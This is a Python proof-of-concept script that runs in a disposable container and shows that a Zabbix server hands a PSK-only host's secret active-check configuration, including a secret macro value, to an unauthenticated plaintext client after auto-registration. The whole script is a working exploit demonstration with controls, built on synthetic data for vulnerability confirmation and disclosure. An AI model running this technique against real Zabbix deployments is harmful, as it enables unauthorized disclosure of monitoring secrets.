#!/usr/bin/env python3
"""A bounded live PoC; all endpoints are fixed to this disposable container."""
import base64,datetime,hashlib,json,os,pathlib,secrets,signal,subprocess,sys,time,traceback,urllib.request

OUT=pathlib.Path(sys.argv[1]); OUT.mkdir(exist_ok=True)
MODE=sys.argv[2] if len(sys.argv)>2 else 'local'
assert MODE in ['local','mac']
ATTACK_IP=os.environ['ATTACK_IP'] if MODE=='mac' else ''
TARGET_IP=os.environ['TARGET_IP'] if MODE=='mac' else ''
START=time.monotonic(); NONCE=secrets.token_hex(6)
HOST='live-victim'; SECRET='LIVE_ONLY_SECRET_'+secrets.token_hex(6)
PSK=secrets.token_hex(32); TOKEN=None; agent=None
PIN='92bf0459aab62b51b964283f7e80a752a1c48398'
events=(OUT/'events.jsonl').open('a',buffering=1)
def utc():return datetime.datetime.now(datetime.timezone.utc).isoformat(timespec='milliseconds')
def event(kind,**data):
 record={'utc':utc(),'elapsed_seconds':round(time.monotonic()-START,3),'kind':kind,**data}
 events.write(json.dumps(record)+'\n');return record
def screen(title,lines):
 print('\033[2J\033[H\033[1;36mZABBIX HIGH VULNERABILITY | LIVE EXECUTION\033[0m')
 print('Actual server + genuine PSK agent + '+('Mac client ATTACK_IP via fixed TCP relay' if MODE=='mac' else 'unprivileged local Python client'))
 print('Commit '+PIN+'   |   Run '+NONCE)
 print('Synthetic data only. Screen captured continuously from a running X11 terminal.')
 print('='*111)
 print('\033[1;33m'+title+'\033[0m\n')
 for line in lines:print(line)
 print(flush=True)
def hold(seconds=7):
 for _ in range(int(seconds*4)):
  print('\0337\033[33;1H\033[2KUTC '+utc()+'  |  elapsed '+str(round(time.monotonic()-START,1))+'s\0338',end='',flush=True)
  time.sleep(.25)
def api(method,params):
 headers={'Content-Type':'application/json'}
 if TOKEN:headers['Authorization']='Bearer '+TOKEN
 req=urllib.request.Request('http://127.0.0.1:8080/api_jsonrpc.php',data=json.dumps({'jsonrpc':'2.0','id':1,'method':method,'params':params}).encode(),headers=headers)
 reply=json.load(urllib.request.urlopen(req,timeout=10))
 safe=json.loads(json.dumps(params))
 for key in ['password','tls_psk']:
  if key in safe:safe[key]='[omitted synthetic setup credential]'
 event('api',method=method,params=safe,result={'authenticated':True} if method=='user.login' and 'result' in reply else reply)
 assert 'result' in reply,reply
 return reply['result']
def sql(query,log=True):
 p=subprocess.run(['psql','-h','127.0.0.1','-U','zabbix','-d','zabbix','-At','-v','ON_ERROR_STOP=1','-c',query],capture_output=True,text=True,check=True)
 if log:event('sql',query=query,result=p.stdout)
 return p.stdout.strip()
REG="SELECT host,tls_accepted,host_metadata FROM autoreg_host WHERE host='live-victim'"
def reload_cache():
 p=subprocess.run(['/src/src/zabbix_server/zabbix_server','-c','/work/zabbix_server.conf','-R','config_cache_reload'],capture_output=True,text=True,check=True)
 event('cache_reload',stdout=p.stdout,stderr=p.stderr);time.sleep(2)
def plaintext(label,metadata):
 if MODE=='mac':
  gate=OUT/'await-client.json'
  phase={'label':label,'metadata':metadata,'host':HOST,'target':TARGET_IP+':19051','client_ip':ATTACK_IP}
  temp=gate.with_suffix('.tmp');temp.write_text(json.dumps(phase)+'\n');temp.replace(gate)
  print('Waiting for the real TCP request from Mac ATTACK_IP...',flush=True)
  deadline=time.monotonic()+120;received=OUT/(label+'-remote.json')
  while not received.exists():
   assert time.monotonic()<deadline,'Timed out waiting for Mac request';hold(1)
  actor=json.loads(received.read_text());gate.unlink(missing_ok=True)
  assert actor['actor_ip']==ATTACK_IP
  actor.pop('credentials_supplied',None)
 else:
  p=subprocess.run(['runuser','-u','nobody','--','python3',str(OUT/'scripts/plaintext_client.py'),metadata],capture_output=True,text=True,timeout=15)
  assert p.returncode==0,p.stderr
  actor=json.loads(p.stdout)
 (OUT/(label+'-request.bin')).write_bytes(base64.b64decode(actor.pop('request_bytes_b64')))
 (OUT/(label+'-response.bin')).write_bytes(base64.b64decode(actor.pop('response_bytes_b64')))
 actor.pop('utc',None)
 event('plaintext_request',label=label,target='127.0.0.1:10051',credentials_supplied=False,**actor)
 if MODE=='mac':print('Actual client source:','ATTACK_IP','| Credentials supplied: NONE',flush=True)
 else:print('Client uid:',actor['actor_uid'],'| Agent PSK file readable:',actor['psk_file_readable'],flush=True)
 return actor['response']
def stop_agent():
 global agent
 if agent is not None:
  if agent.poll() is None:
   os.killpg(agent.pid,signal.SIGTERM)
   try:agent.wait(6)
   except subprocess.TimeoutExpired:os.killpg(agent.pid,signal.SIGKILL);agent.wait()
  event('real_agent_stopped',pid=agent.pid,exit_code=agent.returncode);agent=None
def start_agent():
 global agent
 agent=subprocess.Popen(['/src/src/zabbix_agent/zabbix_agentd','-f','-c','/work/zabbix_agentd.conf'],stdout=(OUT/'agent-console.log').open('a'),stderr=subprocess.STDOUT,start_new_session=True)
 event('real_agent_started',pid=agent.pid,argv=['/src/src/zabbix_agent/zabbix_agentd','-f','-c','/work/zabbix_agentd.conf'])
 deadline=time.monotonic()+25
 while time.monotonic()<deadline:
  if agent.poll() is not None:raise RuntimeError('Real agent exited: '+(OUT/'agent-console.log').read_text()[-2500:])
  row=sql(REG,False)
  if row==HOST+'|2|legitimate-agent':
   time.sleep(.6);return sql(REG)
  time.sleep(.25)
 raise RuntimeError('Real agent did not establish TLS-PSK registration')

try:
 screen('READY TO RUN', ['Waiting for the screen recorder to start.','No saved test output is being played back.'])
 deadline=time.monotonic()+30
 while not (OUT/'recording-started').exists():
  assert time.monotonic()<deadline,'Recorder did not start';time.sleep(.1)
 event('begin',nonce=NONCE,commit=PIN,synthetic_secret=SECRET)
 screen('1 / 7  Provision a fresh, PSK-only host', ['Creating the fixture through the real local Zabbix JSON-RPC API...'])
 TOKEN=api('user.login',{'username':'Admin','password':'zabbix'})
 group=api('hostgroup.create',{'name':'live-isolated'})['groupids'][0]
 hid=api('host.create',{'host':HOST,'groups':[{'groupid':group}], 'interfaces':[{'type':1,'main':1,'useip':1,'ip':'127.0.0.1','dns':'','port':'10050'}], 'tls_accept':2,'tls_connect':2,'tls_psk_identity':'live-agent-identity','tls_psk':PSK,'macros':[{'macro':'{$LIVE.SECRET}','value':SECRET,'type':1}]})['hostids'][0]
 api('item.create',{'name':'live synthetic secret-bearing key','key_':'repro.metric[{$LIVE.SECRET}]','hostid':hid,'type':7,'value_type':4,'delay':'1m'})
 aid=api('action.create',{'name':'live enabled nonmatching autoregistration action','eventsource':2,'status':0,'filter':{'evaltype':0,'conditions':[{'conditiontype':22,'operator':2,'value':'live-never-matches'}]},'operations':[{'operationtype':2}]})['actionids'][0]
 reload_cache()
 pathlib.Path('/work/agent.psk').write_text(PSK+'\n');os.chmod('/work/agent.psk',0o600)
 pathlib.Path('/work/zabbix_agentd.conf').write_text('''LogType=file
LogFile=/work/zabbix_agentd.log
LogFileSize=0
DebugLevel=4
PidFile=/work/zabbix_agentd.pid
AllowRoot=1
StartAgents=0
ServerActive=127.0.0.1:10051
Hostname=live-victim
HostMetadata=legitimate-agent
RefreshActiveChecks=3600
HeartbeatFrequency=0
TLSConnect=psk
TLSPSKIdentity=live-agent-identity
TLSPSKFile=/work/agent.psk
UserParameter=repro.metric[*],echo 1
''')
 screen('1 / 7  Fixture created', ['Host: '+HOST,'tls_accept = 2 (PSK only)    tls_connect = 2 (PSK only)', 'Active item: repro.metric[{$LIVE.SECRET}]','Secret macro: type 1, synthetic value only','Auto-registration action: ENABLED, condition deliberately does not match', '', 'Application services stay in the container; '+('requests arrive from your Mac through the fixed relay.' if MODE=='mac' else 'requests use container loopback.')])
 hold(7)
 screen('2 / 7  Initial unauthenticated control', ['Sending a real plaintext active-check request now.','Target: 127.0.0.1:10051    Credentials: NONE'])
 denied=plaintext('01-baseline','baseline-control')
 assert denied.get('response')=='failed' and SECRET not in json.dumps(denied)
 print(json.dumps(denied,indent=2));print('\n\033[1;32mPASS: plaintext rejected by the host policy.\033[0m',flush=True);hold(8)
 screen('3 / 7  Start the genuine Zabbix agent', ['/src/src/zabbix_agent/zabbix_agentd -f -c /work/zabbix_agentd.conf', 'The agent has its own synthetic PSK and requests active checks over TLS.'])
 before=start_agent()
 log=pathlib.Path('/work/zabbix_agentd.log').read_text(errors='replace')
 assert SECRET in log,'Agent debug log did not contain the expanded active-check key'
 print('\nReal agent PID:',agent.pid,'  Secret-bearing active configuration observed in agent log.')
 print('Agent log:',next(line for line in log.splitlines() if SECRET in line))
 print('SELECT host,tls_accepted,host_metadata FROM autoreg_host;')
 print(before);stop_agent()
 print('\nAgent stopped after registration to keep the next request deterministic.',flush=True);hold(9)
 screen('4 / 7  Unauthenticated plaintext request', [('Mac ATTACK_IP -> TARGET_IP:19051 -> fixed lab relay' if MODE=='mac' else 'Unprivileged Python client (uid 65534) -> 127.0.0.1:10051'), 'Host: '+HOST+'    Metadata: unauthenticated-client', ('Credentials: NONE. No agent PSK is provided to the Mac client.' if MODE=='mac' else 'Credentials: NONE. Client cannot read the agent PSK file.'), 'The response below comes from the actual Zabbix server.'])
 leaked=plaintext('02-disclosure','unauthenticated-client')
 assert leaked.get('response')=='success' and SECRET in json.dumps(leaked)
 print('\033[1;31m'+json.dumps(leaked,indent=2)+'\033[0m')
 print('\n\033[1;31mCONFIRMED: the unauthenticated client received '+SECRET+'\033[0m',flush=True);hold(12)
 screen('5 / 7  Query the persisted database state', ['Real psql queries, executed after the plaintext request.'])
 after=sql(REG);policy=sql("SELECT host,tls_accept,tls_connect FROM hosts WHERE host='live-victim'")
 assert after==HOST+'|1|unauthenticated-client',after
 assert policy==HOST+'|2|2',policy
 print('BEFORE:',before);print('AFTER: ',after)
 print('\nHost policy (host | tls_accept | tls_connect):',policy)
 print('\nRegistration changed; the host policy still requires PSK.',flush=True);hold(9)
 screen('6 / 7  Run the rejection controls', ['Repeating plaintext with the same cached transport...'])
 same=plaintext('03-same-transport','unauthenticated-client')
 assert same.get('response')=='failed' and SECRET not in json.dumps(same)
 print('Same-transport plaintext:',same['response'])
 print('Restoring registration using the genuine PSK agent...',flush=True)
 restored=start_agent();stop_agent()
 api('action.update',{'actionid':aid,'status':1});reload_cache()
 disabled=plaintext('04-disabled-action','disabled-action-control')
 assert disabled.get('response')=='failed' and SECRET not in json.dumps(disabled)
 assert sql(REG)==restored
 print('Plaintext with auto-registration action disabled:',disabled['response'])
 print('\nBoth rejection controls passed.',flush=True);hold(9)
 result={'candidateId':'active-check-transport-rebinding','disposition':'confirmed','nonce':NONCE,'commit':PIN,'finished_utc':utc(),'real_agent_used':True,'agent_received_secret':True,'unauthenticated_client_received_secret':True,'persisted_registration_changed':True,'host_policy_unchanged':True,'same_transport_rejected':True,'disabled_action_rejected':True,'scope':'Local synthetic fixture; no downstream credential use or RCE tested.'}
 result.update(findingId='csf_8e0fc033b4174997045a5346',occurrenceId='occ_5cf24b35a7a1c23a34ebfe25',client_mode=MODE)
 event('result',**result)
 (OUT/'result.json').write_text(json.dumps(result,indent=2)+'\n')
 screen('7 / 7  LIVE TEST COMPLETE — CONFIRMED', ['[PASS] Initial plaintext rejection','[PASS] Real PSK agent received active configuration','[PASS] Unauthenticated Python client received the synthetic secret','[PASS] Registration transport and metadata persisted','[PASS] Host policy stayed PSK-only','[PASS] Same-transport and disabled-action rejection controls','', 'Run nonce: '+NONCE,'The recording and raw events belong to this fresh execution.','No production credentials, downstream account use or RCE tested.'])
 hold(8)
except BaseException as e:
 stop_agent();event('error',error=str(e),traceback=traceback.format_exc())
 (OUT/'result.json').write_text(json.dumps({'disposition':'unresolved','error':str(e),'nonce':NONCE,'finished_utc':utc()},indent=2)+'\n')
 screen('LIVE TEST DID NOT COMPLETE', [str(e)[:110],'The failure and raw outputs are retained; this run is not confirmation.'])
 hold(5);raise
finally:
 stop_agent();events.close()
